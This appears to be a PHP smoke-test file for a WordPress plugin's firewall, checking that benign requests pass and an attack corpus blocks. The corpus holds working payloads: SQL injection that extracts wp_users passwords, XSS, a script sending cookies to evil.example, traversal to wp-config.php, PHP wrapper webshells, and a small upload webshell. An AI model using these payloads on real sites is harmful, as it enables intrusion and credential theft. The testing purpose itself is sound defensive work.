<?php
/**
 * Perdita Core smoke tests: the firewall rules, the wait for init, the log
 * table, and the settings section.
 *
 * Loaded by tests/smoke.php's fragment loop. Every option it touches goes
 * back at the end, and the log entries it adds go away.
 *
 * @package Perdita_Core
 */

defined( 'ABSPATH' ) || exit;

echo "\n--- firewall (tests/smoke-security-firewall.php) ---\n";

require_once PERDITA_CORE_DIR . 'inc/modules/security/class-perdita-firewall-rules.php';
require_once PERDITA_CORE_DIR . 'inc/modules/security/class-perdita-security-firewall-admin.php';

$pfw_orig = array();
foreach ( array( 'perdita_security_settings', 'perdita_core', Perdita_Core_Firewall::DB_OPTION ) as $pfw_name ) {
	$pfw_orig[ $pfw_name ] = get_option( $pfw_name, '__pfw_absent__' );
}
$pfw_tmp = trailingslashit( get_temp_dir() ) . 'pfw-smoke-' . wp_generate_password( 8, false ) . '/';
wp_mkdir_p( $pfw_tmp );

/* ---------- wiring ---------- */

$ok( PHP_INT_MIN + 1 === has_action( 'plugins_loaded', array( 'Perdita_Core_Firewall', 'run' ) ), 'firewall: Core checks the request on plugins_loaded, ahead of every other plugin' );
$pfw_src = (string) file_get_contents( PERDITA_CORE_DIR . 'inc/modules/security/class-perdita-core-firewall.php' ) . (string) file_get_contents( PERDITA_CORE_DIR . 'inc/modules/security/class-perdita-firewall-rules.php' );
$ok( ! preg_match( '/file_put_contents|fopen|fwrite|WP_Filesystem|put_contents|wp_mkdir_p|setcookie/', $pfw_src ), 'firewall: Core writes no file and sets no cookie for the firewall' );
$ok( ! is_dir( PERDITA_CORE_DIR . 'inc/modules/security/firewall' ), 'firewall: Core has no loader and no compiler' );

/* ---------- config for the corpus ---------- */

$pfw_settings = array_merge(
	Perdita_Core_Firewall::defaults(),
	array(
		'firewall'       => true,
		'firewall_mode'  => 'block',
		'disable_xmlrpc' => true,
		'ip_allowlist'   => array( '198.51.100.0/24', '2001:db8:aa::/48', '192.0.2.7' ),
	)
);
$pfw_cfg = Perdita_Core_Firewall::config( $pfw_settings );
$ok( ! empty( $pfw_cfg['enabled'] ) && 'block' === $pfw_cfg['mode'], 'firewall: config() turns the firewall on in block mode from the settings' );
$ok( 8 === count( array_filter( $pfw_cfg['rules'] ) ), 'firewall: every rule category is on once the firewall is on' );

$pfw_ua = 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36';
// Stands for an editor's request: a content match waits for init, where the
// capability lets it through.
$pfw_trust = array( 'pfw_editor' => '1' );
$pfw_li    = array( 'pfw_visitor' => '1' );
$pfw_run   = function ( $req ) use ( $pfw_cfg, $pfw_ua ) {
	$req     = array_merge(
		array(
			'uri'    => '/',
			'server' => array(),
			'get'    => array(),
			'post'   => array(),
			'cookie' => array(),
			'files'  => array(),
			'body'   => null,
			'config' => $pfw_cfg,
		),
		$req
	);
	$srv     = $req['server'];
	$body    = $req['body'];
	$verdict = Perdita_Firewall_Rules::run(
		$req['config'],
		array(
			'uri'       => $req['uri'],
			'type'      => isset( $srv['CONTENT_TYPE'] ) ? $srv['CONTENT_TYPE'] : '',
			'ua'        => isset( $srv['HTTP_USER_AGENT'] ) ? $srv['HTTP_USER_AGENT'] : $pfw_ua,
			'ip'        => isset( $srv['REMOTE_ADDR'] ) ? $srv['REMOTE_ADDR'] : '203.0.113.50',
			'server_ip' => '10.0.0.5',
			// What request() does with each source.
			'get'       => Perdita_Core_Firewall::clean_values( $req['get'] ),
			'post'      => Perdita_Core_Firewall::clean_values( $req['post'] ),
			'cookie'    => Perdita_Core_Firewall::clean_values( $req['cookie'] ),
			'files'     => $req['files'],
			'body'      => null === $body ? null : function () use ( $body ) {
				return $body;
			},
		)
	);
	if ( isset( $req['cookie']['pfw_editor'] ) && Perdita_Core_Firewall::should_wait( $verdict, true ) ) {
		$verdict['action']  = 'allow';
		$verdict['trusted'] = true;
	}
	return $verdict;
};

/* ---------- false-positive corpus: must pass in block mode ---------- */

$pfw_gutenberg = wp_json_encode(
	array(
		'id'      => 42,
		'title'   => 'Spring menu: Select Union Jack scones',
		'content' => "<!-- wp:paragraph {\"align\":\"center\"} -->\n<p class=\"has-text-align-center\">Hi <strong>there</strong>, it's O'Brien's <a href=\"https://example.org/a?b=1&amp;c=2\">menu</a>.</p>\n<!-- /wp:paragraph -->\n<!-- wp:html -->\n<blockquote class=\"twitter-tweet\"><a href=\"https://twitter.com/x/status/1\">tweet</a></blockquote><script async src=\"https://platform.twitter.com/widgets.js\" charset=\"utf-8\"></script>\n<!-- /wp:html -->\n<!-- wp:code --><pre class=\"wp-block-code\"><code>SELECT id FROM wp_posts WHERE post_status = 'publish' -- newest first</code></pre><!-- /wp:code -->",
		'status'  => 'publish',
		'meta'    => array( 'footnotes' => '' ),
	)
);
$pfw_gutenberg_plain = wp_json_encode(
	array(
		'id'      => 43,
		'content' => "<!-- wp:paragraph -->\n<p>How to select a union rep, and why 1 Union Select Rd is our address.</p>\n<!-- /wp:paragraph -->\n<!-- wp:image {\"id\":7,\"sizeSlug\":\"large\",\"linkDestination\":\"none\"} -->\n<figure class=\"wp-block-image size-large\"><img src=\"https://example.org/wp-content/uploads/a.jpg\" alt=\"\" class=\"wp-image-7\"/></figure>\n<!-- /wp:image -->",
	)
);
$pfw_post_data = http_build_query(
	array(
		'billing_first_name' => "D'Arcy",
		'billing_last_name'  => "O'Brien",
		'billing_address_1'  => '1 Union Select Rd',
		'billing_address_2'  => 'Apt 4, Select Union Building',
		'billing_city'       => 'Springfield',
		'billing_email'      => 'darcy+shop@example.com',
		'order_comments'     => "Leave it by the door -- thanks! Don't ring.",
	)
);
$pfw_benign = array(
	'classic post save with HTML and a script embed (trusted)' => array(
		'uri'    => '/wp-admin/post.php',
		'server' => array( 'REQUEST_METHOD' => 'POST' ),
		'cookie' => $pfw_trust,
		'post'   => array(
			'action'       => 'editpost',
			'post_ID'      => '42',
			'post_title'   => 'Drop Table: our new desk',
			'content'      => '<p>See <a href="https://example.org">this</a>.</p><script src="https://platform.twitter.com/widgets.js"></script><iframe src="https://www.youtube.com/embed/x"></iframe> <img src="a.jpg" onerror="this.remove()">',
			'_wpnonce'     => 'abc123',
			'post_status'  => 'publish',
			'tax_input'    => array( 'post_tag' => 'sql, union, select' ),
		),
	),
	'Gutenberg REST save with a script embed (trusted)' => array(
		'uri'    => '/wp-json/wp/v2/posts/42?_locale=user',
		'server' => array( 'REQUEST_METHOD' => 'POST', 'CONTENT_TYPE' => 'application/json' ),
		'cookie' => $pfw_trust,
		'body'   => $pfw_gutenberg,
	),
	'Gutenberg REST save of plain blocks (untrusted)' => array(
		'uri'    => '/wp-json/wp/v2/posts/43?_locale=user',
		'server' => array( 'REQUEST_METHOD' => 'POST', 'CONTENT_TYPE' => 'application/json' ),
		'body'   => $pfw_gutenberg_plain,
	),
	'WooCommerce checkout with 1 Union Select Rd and a Drop Table product (untrusted)' => array(
		'uri'    => '/?wc-ajax=checkout',
		'get'    => array( 'wc-ajax' => 'checkout' ),
		'server' => array( 'REQUEST_METHOD' => 'POST' ),
		'cookie' => array(
			'woocommerce_cart_hash'        => 'f1e2d3c4b5a6',
			'wp_woocommerce_session_abc'   => '7||1731900000||1731896400||a1b2c3d4e5f6',
			'woocommerce_items_in_cart'    => '1',
		),
		'post'   => array(
			'billing_first_name'                  => "D'Arcy",
			'billing_last_name'                   => "O'Brien",
			'billing_company'                     => 'Union Select & Sons',
			'billing_country'                     => 'US',
			'billing_address_1'                   => '1 Union Select Rd',
			'billing_address_2'                   => 'Apt 4, Select Union Building',
			'billing_city'                        => 'Springfield',
			'billing_state'                       => 'IL',
			'billing_postcode'                    => '62701',
			'billing_phone'                       => '(217) 555-0100',
			'billing_email'                       => 'darcy+shop@example.com',
			'order_comments'                      => "Leave it by the door -- thanks! Don't ring. I'll be at 1 Union Square.",
			'shipping_method'                     => array( 'flat_rate:1' ),
			'payment_method'                      => 'stripe',
			'cart'                                => array( 'a1b2c3' => array( 'qty' => '2', 'name' => 'Drop Table' ) ),
			'woocommerce-process-checkout-nonce'  => '9f8e7d6c5b',
			'_wp_http_referer'                    => '/?wc-ajax=update_order_review',
		),
	),
	'WooCommerce update_order_review with serialized post_data (untrusted)' => array(
		'uri'    => '/?wc-ajax=update_order_review',
		'get'    => array( 'wc-ajax' => 'update_order_review' ),
		'server' => array( 'REQUEST_METHOD' => 'POST' ),
		'post'   => array(
			'security'  => '1a2b3c4d5e',
			'payment_method' => 'stripe',
			'country'   => 'US',
			'address'   => '1 Union Select Rd',
			'post_data' => $pfw_post_data,
		),
	),
	'comment with <b> and a URL (untrusted)' => array(
		'uri'    => '/wp-comments-post.php',
		'server' => array( 'REQUEST_METHOD' => 'POST', 'HTTP_REFERER' => 'https://example.org/hello-world/' ),
		'post'   => array(
			'comment'         => "Great post! <b>Bold</b> and <a href=\"https://example.org/a?b=1&c=2\">a link</a>. I'd select the union option -- it's the best. 5 > 3 and x=y.",
			'author'          => "Seán O'Connor",
			'email'           => 'sean@example.org',
			'url'             => 'https://example.org/?p=5&utm_source=x',
			'comment_post_ID' => '5',
			'comment_parent'  => '0',
		),
	),
	'search for "how to select a union rep" (untrusted)' => array(
		'uri' => '/?s=how+to+select+a+union+rep',
		'get' => array( 's' => 'how to select a union rep' ),
	),
	'search for a product named Drop Table (untrusted)' => array(
		'uri' => '/?s=drop+table&post_type=product',
		'get' => array( 's' => 'drop table', 'post_type' => 'product' ),
	),
	'Customizer save with CSS and an HTML widget (trusted)' => array(
		'uri'    => '/wp-admin/admin-ajax.php',
		'server' => array( 'REQUEST_METHOD' => 'POST' ),
		'cookie' => $pfw_trust,
		'post'   => array(
			'wp_customize'             => 'on',
			'action'                   => 'customize_save',
			'customize_theme'          => 'perdita',
			'customize_changeset_uuid' => '4d3c2b1a-0000-4000-8000-123456789abc',
			'nonce'                    => 'a1b2c3d4e5',
			'customized'               => wp_json_encode(
				array(
					'custom_css[perdita]'  => 'body{background:url("data:image/svg+xml;base64,PHN2Zz4=")} .x::before{content:"\'--"}',
					'widget_custom_html[2]' => array( 'content' => '<script>window.dataLayer=window.dataLayer||[];</script><div onclick="go()">Go</div>' ),
					'blogname'             => "Bob's Union Select Café",
				)
			),
		),
	),
	'admin-ajax heartbeat (untrusted)' => array(
		'uri'    => '/wp-admin/admin-ajax.php',
		'server' => array( 'REQUEST_METHOD' => 'POST' ),
		'post'   => array(
			'action'    => 'heartbeat',
			'_nonce'    => '0a1b2c3d4e',
			'screen_id' => 'post',
			'has_focus' => 'false',
			'interval'  => '60',
			'data'      => array(
				'wp-refresh-post-lock' => array( 'post_id' => '42', 'lock' => '1731900000:1' ),
				'wp-refresh-post-nonces' => array( 'post_id' => '42' ),
			),
		),
	),
	'login with a password full of quotes and -- (untrusted)' => array(
		'uri'    => '/wp-login.php',
		'server' => array( 'REQUEST_METHOD' => 'POST' ),
		'post'   => array(
			'log'         => 'admin',
			'pwd'         => "p@ss' OR '1'='1'-- <script>",
			'rememberme'  => 'forever',
			'wp-submit'   => 'Log In',
			'redirect_to' => 'https://example.org/wp-admin/',
			'testcookie'  => '1',
		),
	),
	'password reset with quotes in both fields (untrusted)' => array(
		'uri'    => '/wp-login.php?action=resetpass',
		'get'    => array( 'action' => 'resetpass' ),
		'server' => array( 'REQUEST_METHOD' => 'POST' ),
		'post'   => array(
			'pass1'     => "a'b\"c-- #1=1",
			'pass2'     => "a'b\"c-- #1=1",
			'rp_key'    => 'AbCdEf123',
			'wp-submit' => 'Save Password',
		),
	),
	'REST comment from a visitor (untrusted)' => array(
		'uri'    => '/wp-json/wp/v2/comments',
		'server' => array( 'REQUEST_METHOD' => 'POST', 'CONTENT_TYPE' => 'application/json; charset=utf-8' ),
		'body'   => wp_json_encode( array( 'post' => 5, 'author_name' => "Zoë O'Neil", 'content' => 'Loved it. Will <em>select</em> the union tour -- 10/10.' ) ),
	),
	'WooCommerce Store API add to cart (untrusted)' => array(
		'uri'    => '/wp-json/wc/store/v1/cart/add-item',
		'server' => array( 'REQUEST_METHOD' => 'POST', 'CONTENT_TYPE' => 'application/json' ),
		'body'   => wp_json_encode( array( 'id' => 12, 'quantity' => 1, 'variation' => array( array( 'attribute' => 'Size', 'value' => "Kids' L" ) ) ) ),
	),
	'image upload from a visitor (untrusted)' => array(
		'uri'    => '/contact/',
		'server' => array( 'REQUEST_METHOD' => 'POST' ),
		'files'  => array(
			'photo' => array( 'name' => 'holiday photo.jpg', 'type' => 'image/jpeg', 'tmp_name' => '', 'error' => 0, 'size' => 1000 ),
		),
	),
	'pretty permalink with select and union in the slug (untrusted)' => array(
		'uri' => '/2026/11/how-to-select-a-union-rep/',
	),
	'plain GET with tracking args (untrusted)' => array(
		'uri' => '/shop/?utm_source=news&utm_medium=email&fbclid=IwAR0abc',
		'get' => array( 'utm_source' => 'news', 'utm_medium' => 'email', 'fbclid' => 'IwAR0abc' ),
	),
	'oEmbed proxy for a YouTube URL (untrusted)' => array(
		'uri' => '/wp-json/oembed/1.0/proxy?url=https%3A%2F%2Fwww.youtube.com%2Fwatch%3Fv%3Dabc',
		'get' => array( 'url' => 'https://www.youtube.com/watch?v=abc' ),
	),
	'redirect_to on a login link (untrusted)' => array(
		'uri' => '/wp-login.php?redirect_to=https%3A%2F%2Fexample.org%2Fwp-admin%2F&reauth=1',
		'get' => array( 'redirect_to' => 'https://example.org/wp-admin/', 'reauth' => '1' ),
	),
	'wp-cron loopback from 127.0.0.1' => array(
		'uri'    => '/wp-cron.php?doing_wp_cron=1731900000.1234567890',
		'server' => array( 'REMOTE_ADDR' => '127.0.0.1', 'HTTP_USER_AGENT' => 'WordPress/7.1.5; https://example.org' ),
		'get'    => array( 'doing_wp_cron' => '1731900000.1234567890' ),
	),
	'site health loopback with a WordPress user agent' => array(
		'uri'    => '/wp-admin/site-health.php?health-check-test-wp_version_check=1',
		'server' => array( 'REMOTE_ADDR' => '10.0.0.5', 'HTTP_USER_AGENT' => 'WordPress/7.1.5; https://example.org' ),
		'get'    => array( 'health-check-test-wp_version_check' => '1' ),
	),
	'.well-known request (untrusted)' => array(
		'uri' => '/.well-known/acme-challenge/abc123',
	),
);
foreach ( $pfw_benign as $pfw_label => $pfw_req ) {
	$pfw_v = $pfw_run( $pfw_req );
	$ok( 'allow' === $pfw_v['action'], 'firewall false positives: ' . $pfw_label . ' passes in block mode' . ( 'allow' === $pfw_v['action'] ? '' : ' (got ' . $pfw_v['rule'] . ' on ' . $pfw_v['field'] . ': ' . $pfw_v['match'] . ')' ) );
}
$ok( 'cron_loopback' === $pfw_run( $pfw_benign['wp-cron loopback from 127.0.0.1'] )['reason'], 'firewall: the wp-cron loopback skips inspection' );
$ok( true === $pfw_run( $pfw_benign['Gutenberg REST save with a script embed (trusted)'] )['trusted'], 'firewall: a valid trust cookie marks the request trusted' );

/* ---------- attack corpus: must block ---------- */

$pfw_attacks = array(
	// sqlmap and classic SQL injection.
	"1' OR '1'='1",
	"' or 1=1--",
	'1 AND 1=1',
	"1' AND 1234=1234 AND 'abcd'='abcd",
	'-1 UNION SELECT 1,2,3--',
	"1' UNION ALL SELECT NULL,NULL,CONCAT(0x7162787671,0x4b4c4d,0x716a6b7a71)-- -",
	'1/**/UNION/**/SELECT/**/user_login,user_pass/**/FROM/**/wp_users',
	'1 /*!50000UNION*/ /*!50000SELECT*/ 1,2',
	'1 AND SLEEP(5)',
	"1' AND (SELECT 1234 FROM (SELECT(SLEEP(5)))abcd)-- x",
	"1;WAITFOR DELAY '0:0:5'--",
	'1 AND BENCHMARK(5000000,MD5(1))',
	'1 AND extractvalue(1,concat(0x7e,version()))',
	'1 and updatexml(1,concat(0x7e,(select user())),1)',
	"admin'--",
	"admin' #",
	"1'; DROP TABLE wp_users;--",
	'%2527%20OR%25201%3D1--',
	"1' ORDER BY 10--",
	'1 UNION SELECT table_name FROM information_schema.tables',
	'1 AND ASCII(SUBSTRING((SELECT user_pass FROM wp_users LIMIT 1),1,1))>64',
	'1 UNION SELECT @@version',
	"1' AND 1=1 UNION SELECT LOAD_FILE('/etc/passwd')-- -",
	"1 INTO OUTFILE '/var/www/shell.php'",
	// XSS cheat sheet.
	'<script>alert(1)</script>',
	'"><script>alert(String.fromCharCode(88,83,83))</script>',
	'<img src=x onerror=alert(1)>',
	'<svg/onload=alert(document.domain)>',
	'<body onload=alert(1)>',
	'<a href="javascript:alert(1)">x</a>',
	'<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">x</a>',
	'<a href="jav&#x09;ascript:alert(1)">x</a>',
	'%3Cscript%3Ealert(1)%3C%2Fscript%3E',
	'%253Cscript%253Ealert(1)%253C%252Fscript%253E',
	'<iframe src="//evil.example"></iframe>',
	'<div style="width:expression(alert(1))">',
	"';alert(1)//",
	'<details open ontoggle=alert(1)>',
	'<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>',
	// Traversal, LFI, wrappers.
	'../../wp-config.php',
	'....//....//etc/passwd',
	'..%2F..%2F..%2Fetc%2Fpasswd',
	'php://filter/convert.base64-encode/resource=wp-config.php',
	"image.jpg\0.php",
	'data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOyA/Pg==',
	'..\\..\\..\\windows\\win.ini',
	'expect://id',
	'phar://uploads/evil.jpg',
	// Remote includes.
	'http://evil.example/shell.txt?',
	'-d allow_url_include=1 -d auto_prepend_file=php://input',
);
foreach ( $pfw_attacks as $pfw_payload ) {
	$pfw_v = $pfw_run(
		array(
			'uri' => '/?id=1',
			'get' => array( 'id' => $pfw_payload ),
		)
	);
	$ok( 'block' === $pfw_v['action'], 'firewall attacks: query payload blocks: ' . substr( str_replace( "\0", '\\0', $pfw_payload ), 0, 70 ) . ( 'block' === $pfw_v['action'] ? ' (' . $pfw_v['rule'] . ')' : '' ) );
}
$pfw_v = $pfw_run(
	array(
		'uri' => '/?file=x',
		'get' => array( 'file' => 'https://evil.example/shell' ),
	)
);
$ok( 'rfi-002' === $pfw_v['rule'], 'firewall attacks: a remote URL in an include-style parameter blocks as rfi-002' );
$pfw_v = $pfw_run(
	array(
		'uri' => '/?file=x',
		'get' => array( 'file' => 'https://' . $pfw_cfg['host'] . '/a.pdf' ),
	)
);
$ok( 'allow' === $pfw_v['action'], 'firewall: a URL to this site in an include-style parameter passes' );
$pfw_v = $pfw_run(
	array(
		'uri'    => '/wp-comments-post.php',
		'server' => array( 'REQUEST_METHOD' => 'POST' ),
		'post'   => array( 'comment' => 'nice <script>document.location="https://evil.example/?c="+document.cookie</script>' ),
	)
);
$ok( 'block' === $pfw_v['action'] && 'post:comment' === $pfw_v['field'] && 'xss' === $pfw_v['category'], 'firewall attacks: a script in a comment blocks, and the verdict names post:comment' );
$pfw_v = $pfw_run(
	array(
		'uri'    => '/wp-json/wp/v2/comments',
		'server' => array( 'REQUEST_METHOD' => 'POST', 'CONTENT_TYPE' => 'application/json' ),
		'body'   => wp_json_encode( array( 'post' => 5, 'content' => '<img src=x onerror=alert(1)>' ) ),
	)
);
$ok( 'block' === $pfw_v['action'] && 'json:content' === $pfw_v['field'], 'firewall attacks: an XSS payload in an untrusted JSON body blocks as json:content' );
$pfw_v = $pfw_run(
	array(
		'uri'    => '/',
		'cookie' => array( 'tracking' => "1' AND SLEEP(5)-- x" ),
	)
);
$ok( 'block' === $pfw_v['action'] && 'cookie:tracking' === $pfw_v['field'], 'firewall attacks: SQL injection in a cookie blocks' );
$pfw_v = $pfw_run(
	array(
		'uri'    => '/',
		'cookie' => array( 'note' => '<script>alert(1)</script>' ),
	)
);
$ok( 'allow' === $pfw_v['action'], 'firewall: cookies get the SQL injection rules only' );
$pfw_v = $pfw_run( array( 'server' => array( 'HTTP_USER_AGENT' => "Mozilla/5.0' AND SLEEP(5)-- x" ) ) );
$ok( 'block' === $pfw_v['action'] && 'ua' === $pfw_v['field'], 'firewall attacks: SQL injection in the user agent blocks' );

$pfw_requests = array(
	'sqlmap user agent'     => array( 'server' => array( 'HTTP_USER_AGENT' => 'sqlmap/1.8.11#stable (https://sqlmap.org)' ) ),
	'WPScan user agent'     => array( 'server' => array( 'HTTP_USER_AGENT' => 'WPScan v3.8.27 (https://wpscan.com/wordpress-security-scanner)' ) ),
	'Nikto user agent'      => array( 'server' => array( 'HTTP_USER_AGENT' => 'Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000001)' ) ),
	'Nuclei user agent'     => array( 'server' => array( 'HTTP_USER_AGENT' => 'Nuclei - Open-source project (github.com/projectdiscovery/nuclei)' ) ),
	'.env probe'            => array( 'uri' => '/.env' ),
	'.env.production probe' => array( 'uri' => '/.env.production' ),
	'.git/config probe'     => array( 'uri' => '/.git/config' ),
	'wp-config.php.bak'     => array( 'uri' => '/wp-config.php.bak' ),
	'wp-config.php~'        => array( 'uri' => '/wp-config.php~' ),
	'debug.log'             => array( 'uri' => '/wp-content/debug.log' ),
	'database dump'         => array( 'uri' => '/backup.sql' ),
	'xmlrpc.php while XML-RPC is off' => array( 'uri' => '/xmlrpc.php', 'server' => array( 'REQUEST_METHOD' => 'POST' ) ),
	'traversal in the path' => array( 'uri' => '/wp-content/plugins/x/download.php/..%2F..%2F..%2Fwp-config.php' ),
);
foreach ( $pfw_requests as $pfw_label => $pfw_req ) {
	$pfw_v = $pfw_run( $pfw_req );
	$ok( 'block' === $pfw_v['action'], 'firewall attacks: ' . $pfw_label . ' blocks' . ( 'block' === $pfw_v['action'] ? ' (' . $pfw_v['rule'] . ')' : '' ) );
}
$pfw_v = $pfw_run(
	array(
		'uri'    => '/',
		'cookie' => $pfw_trust,
		'server' => array( 'HTTP_USER_AGENT' => 'sqlmap/1.8.11#stable (https://sqlmap.org)' ),
	)
);
$ok( 'block' === $pfw_v['action'], 'firewall: the trust cookie never skips the scanner and probe rules' );
$pfw_v = $pfw_run( array( 'uri' => '/wp-config-sample.php' ) );
$ok( 'allow' === $pfw_v['action'], 'firewall: wp-config-sample.php is no probe' );

// Uploads.
$pfw_shell = $pfw_tmp . 'upload.tmp';
file_put_contents( $pfw_shell, "GIF89a\n<?php system(\$_GET['c']); ?>" );
$pfw_jpg = $pfw_tmp . 'photo.tmp';
file_put_contents( $pfw_jpg, "\xFF\xD8\xFF\xE0 plain image bytes" );
foreach ( array( 'shell.php', 'shell.php.jpg', 'shell.PhTmL', 'shell.php5', '.htaccess', 'x.phar' ) as $pfw_name ) {
	$pfw_v = $pfw_run(
		array(
			'server' => array( 'REQUEST_METHOD' => 'POST' ),
			'files'  => array( 'upload' => array( 'name' => $pfw_name, 'tmp_name' => $pfw_jpg, 'error' => 0, 'size' => 10 ) ),
		)
	);
	$ok( 'upload-001' === $pfw_v['rule'], 'firewall attacks: an untrusted upload named ' . $pfw_name . ' blocks' );
}
$pfw_v = $pfw_run(
	array(
		'server' => array( 'REQUEST_METHOD' => 'POST' ),
		'files'  => array( 'upload' => array( 'name' => array( 'a.jpg', 'b.gif' ), 'tmp_name' => array( $pfw_jpg, $pfw_shell ), 'error' => array( 0, 0 ), 'size' => array( 10, 10 ) ) ),
	)
);
$ok( 'upload-002' === $pfw_v['rule'] && 'file:upload' === $pfw_v['field'], 'firewall attacks: PHP code inside an image upload blocks (multi-file field)' );
$pfw_v = $pfw_run(
	array(
		'server' => array( 'REQUEST_METHOD' => 'POST' ),
		'cookie' => $pfw_trust,
		'files'  => array( 'async-upload' => array( 'name' => 'plugin-file.php', 'tmp_name' => $pfw_shell, 'error' => 0, 'size' => 10 ) ),
	)
);
$ok( 'allow' === $pfw_v['action'], 'firewall: a trusted user can upload a PHP file (the content rules skip trusted requests)' );

/* ---------- modes, allowlist, exclusions ---------- */

$pfw_monitor         = $pfw_cfg;
$pfw_monitor['mode'] = 'monitor';
$pfw_v               = $pfw_run(
	array(
		'config' => $pfw_monitor,
		'get'    => array( 'id' => "1' OR '1'='1" ),
	)
);
$ok( 'monitor' === $pfw_v['action'] && 'sqli-005' === $pfw_v['rule'], 'firewall: monitor mode reports the match and lets the request through' );
$pfw_off            = $pfw_cfg;
$pfw_off['enabled'] = false;
$ok( 'allow' === $pfw_run( array( 'config' => $pfw_off, 'get' => array( 'id' => "1' OR '1'='1" ) ) )['action'], 'firewall: a config with enabled false allows everything' );

foreach ( array( '198.51.100.77', '192.0.2.7', '2001:db8:aa:1::5' ) as $pfw_ip ) {
	$pfw_v = $pfw_run(
		array(
			'server' => array( 'REMOTE_ADDR' => $pfw_ip, 'HTTP_USER_AGENT' => 'sqlmap/1.8' ),
			'get'    => array( 'id' => "1' OR '1'='1" ),
		)
	);
	$ok( 'allow' === $pfw_v['action'] && 'allowlist' === $pfw_v['reason'], 'firewall: allowlisted ' . $pfw_ip . ' skips every rule (CIDR and exact, IPv4 and IPv6)' );
}
$ok( 'block' === $pfw_run( array( 'server' => array( 'REMOTE_ADDR' => '198.51.101.1' ), 'get' => array( 'id' => "1' OR '1'='1" ) ) )['action'], 'firewall: an address next to the allowlisted /24 still gets inspected' );

$pfw_ex               = $pfw_cfg;
$pfw_ex['exclusions'] = array(
	array( 'rule' => 'sqli-005', 'path' => '/wp-json/my-plugin/', 'param' => 'q' ),
	array( 'rule' => 'xss', 'path' => '/wp-admin/admin-ajax.php', 'param' => '' ),
);
$ok( 'allow' === $pfw_run( array( 'config' => $pfw_ex, 'uri' => '/wp-json/my-plugin/v1/find', 'get' => array( 'q' => "1' OR '1'='1" ) ) )['action'], 'firewall exclusions: a rule id excluded for one path and parameter passes there' );
$ok( 'block' === $pfw_run( array( 'config' => $pfw_ex, 'uri' => '/wp-json/my-plugin/v1/find', 'get' => array( 'other' => "1' OR '1'='1" ) ) )['action'], 'firewall exclusions: the same payload in another parameter still blocks' );
$ok( 'block' === $pfw_run( array( 'config' => $pfw_ex, 'uri' => '/elsewhere/', 'get' => array( 'q' => "1' OR '1'='1" ) ) )['action'], 'firewall exclusions: the same payload on another path still blocks' );
$ok( 'sqli-003' === $pfw_run( array( 'config' => $pfw_ex, 'uri' => '/wp-json/my-plugin/v1/find', 'get' => array( 'q' => "1' OR '1'='1' AND SLEEP(5)" ) ) )['rule'], 'firewall exclusions: an excluded rule never hides a second rule in the same value' );
$ok( 'allow' === $pfw_run( array( 'config' => $pfw_ex, 'uri' => '/wp-admin/admin-ajax.php', 'server' => array( 'REQUEST_METHOD' => 'POST' ), 'post' => array( 'html' => '<script>x</script>' ) ) )['action'], 'firewall exclusions: a category excluded on a path covers every parameter there' );

/* ---------- review regressions ---------- */

// Finding 1: UNION SELECT ... FROM with an alias, from(table), or a quoted table.
foreach ( array(
	'-1 union select user_pass from(wp_users)',
	'-1 union select user_pass from wp_users x',
	"-1 union select user_pass from wp_users\nwhere id=1",
	'-1 union select user_login,user_pass from wp_users x',
	'-1 union select user_pass from wordpress.wp_users x',
	'-1 union select user_pass from `wp_users` x',
	'-1 UNION ALL SELECT user_pass FROM wp_users u',
	'-1 union distinct select(user_pass)from(wp_users)',
	'-1 union select user_pass from wp_users limit 1',
) as $pfw_payload ) {
	$pfw_v = $pfw_run( array( 'get' => array( 'id' => $pfw_payload ) ) );
	$ok( 'block' === $pfw_v['action'] && 'sqli' === $pfw_v['category'], 'firewall finding 1: UNION extraction blocks: ' . str_replace( "\n", '\\n', $pfw_payload ) . ( $pfw_v['rule'] ? ' (' . $pfw_v['rule'] . ')' : '' ) );
}
foreach ( array( '1 Union Select Rd', 'Union Select & Sons', 'We select union reps from every shop' ) as $pfw_text ) {
	$ok( 'allow' === $pfw_run( array( 'get' => array( 'q' => $pfw_text ) ) )['action'], 'firewall finding 1: prose passes: ' . $pfw_text );
}

// Finding 2: no depth stops the walk, and a request past the value cap is an anomaly.
foreach ( array( 17, 25, 200 ) as $pfw_depth ) {
	$pfw_deep = "1' or '1'='1";
	for ( $pfw_i = 0; $pfw_i < $pfw_depth; $pfw_i++ ) {
		$pfw_deep = array( 'x' => $pfw_deep );
	}
	$pfw_vp = $pfw_run( array( 'server' => array( 'REQUEST_METHOD' => 'POST' ), 'post' => array( 'p' => $pfw_deep ) ) );
	$pfw_vg = $pfw_run( array( 'get' => array( 'p' => $pfw_deep ) ) );
	$ok( 'sqli-005' === $pfw_vp['rule'] && 'sqli-005' === $pfw_vg['rule'], 'firewall finding 2: a payload ' . $pfw_depth . ' levels deep blocks in POST and GET' );
}
$pfw_json = "\"1' or '1'='1\"";
for ( $pfw_i = 0; $pfw_i < 100; $pfw_i++ ) {
	$pfw_json = '{"x":' . $pfw_json . '}';
}
$pfw_jsrv = array( 'REQUEST_METHOD' => 'POST', 'CONTENT_TYPE' => 'application/json' );
$ok( 'sqli-005' === $pfw_run( array( 'server' => $pfw_jsrv, 'body' => $pfw_json ) )['rule'], 'firewall finding 2: a JSON payload 100 levels deep blocks (decoded to depth 512)' );
$pfw_json = str_repeat( '[', 600 ) . '1' . str_repeat( ']', 600 );
$pfw_v    = $pfw_run( array( 'server' => $pfw_jsrv, 'body' => $pfw_json ) );
$ok( 'anomaly-001' !== $pfw_v['rule'] && 'anomaly-002' === $pfw_v['rule'] && 'block' === $pfw_v['action'], 'firewall finding 2: JSON deeper than 512 levels blocks as anomaly-002' );
$pfw_json = wp_json_encode( array( 'content' => "1' or '1'='1", 'pad' => str_repeat( 'a', 300000 ) ) );
$ok( 'sqli-005' === $pfw_run( array( 'server' => $pfw_jsrv, 'body' => $pfw_json ) )['rule'], 'firewall finding 2: a JSON body over 256 KB decodes and blocks' );
$pfw_many = array_fill( 0, Perdita_Firewall_Rules::LEAF_CAP + 5, 'ok' );
$pfw_v    = $pfw_run( array( 'server' => $pfw_jsrv, 'body' => wp_json_encode( array( 'list' => $pfw_many ) ) ) );
